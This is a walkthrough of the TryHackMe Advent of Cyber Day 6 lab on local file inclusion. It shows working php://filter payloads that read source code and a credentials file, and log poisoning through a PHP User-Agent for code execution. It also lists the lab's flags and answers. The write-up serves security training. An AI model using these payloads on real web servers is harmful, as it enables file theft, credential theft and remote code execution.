# Advent of Cyber - Day 6

### Question 1

Deploy the attached VM and look around. What is the entry point for our web application?

Scan the endpoint with `nmap -sV -sC -vv $ip`

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/1.png?raw=true)

Answer: `err`

### Question 2

Use the entry point to perform LFI to read the `/etc/flag` file. What is the flag?

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/2.png?raw=true)

Answer: `THM{d29e08941cf7fe41df55f1a7da6c4c06}`

### Question 3

Use the PHP filter technique to read the source code of the `index.php`. What is the $flag variable's value?

If we try the standard LFI bypass without a filter for `index.php` (url below), we encounter an error.

`http://$ip/index.php?err=php://filter/resource=index.php`

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/3-1.png?raw=true)

The reason for this is that it's rendering the PHP instead of just displaying the text, and this is where the filter bypass using Base64 comes into play, using the following url: `http://$ip/index.php?err=php://filter/convert.base64-encode/resource=index.php`

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/3-2.png?raw=true)

If we throw this into [CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true)), we get the following output, including our flag.

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/3-3.png?raw=true)

Answer: `THM{791d43d46018a0d89361dbf60d5d9eb8}`

### Question 4

McSkidy forgot his login credential. Can you help him to login in order to recover one of the server's passwords?

Now that you read the index.php, there is a login credential PHP file's path. Use the PHP filter technique to read its content. What are the username and password?

From the previous question's `index.php` file, we can see that there is another file at `./includes/creds.php`.

If we apply the same method as earlier, we can access it's contents at `http://$ip/index.php?err=php://filter/convert.base64-encode/resource=./includes/creds.php`.

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/4-1.png?raw=true)

If we throw that in CyberChef, we get the following:

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/4-2.png?raw=true)

Answer: `McSkidy:A0C315Aw3s0m`

### Question 5

Use the credentials to login into the web application. Help McSkidy to recover the server's password. What is the password of the flag.thm.aoc server? 

If we go to the original URL, `http://$ip/index.php?err=error.txt` we can click the `login` link at the bottom.

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/5-1.png?raw=true)

We then go to "Password Recovery", and we can see our password/flag:

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/5-2.png?raw=true)

`THM{552f313b52e3c3dbf5257d8c6db7f6f1}`

### Question 6

The web application logs all users' requests, and only authorized users can read the log file. Use the LFI to gain RCE via the log file page. What is the hostname of the webserver? The log file location is at `./includes/logs/app_access.log`.

`curl -A "<?php phpinfo();?>" http://$ip.p.thmlabs.com/login.php` 

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/6-1.png?raw=true)

`http://$ip/index.php?err=php://filter/resource=includes/logs/app_access.log`

![](https://github.com/AtomicNicos/knowledge-base/blob/main/writeup_resources/aoc3/day6/6-2.png?raw=true)

Answer: `lfi-aoc-awesome-59aedca683fff9261263bb084880c965`

### Question 7

Bonus: The current PHP configuration stores the PHP session files in /tmp. Use the LFI to call the PHP session file to get your PHP code executed. 

